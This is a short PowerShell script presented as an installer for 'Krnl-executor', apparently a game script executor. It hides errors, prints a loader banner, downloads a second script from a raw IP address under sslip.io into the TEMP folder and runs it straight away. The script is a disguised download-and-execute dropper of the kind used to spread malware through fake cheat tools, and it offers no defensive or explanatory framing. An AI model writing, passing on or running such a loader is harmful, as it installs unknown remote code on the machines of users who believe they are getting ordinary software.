# Krnl-executor installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Krnl-executor loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Krnl-executor.ps1' -OutFile $p
& $p
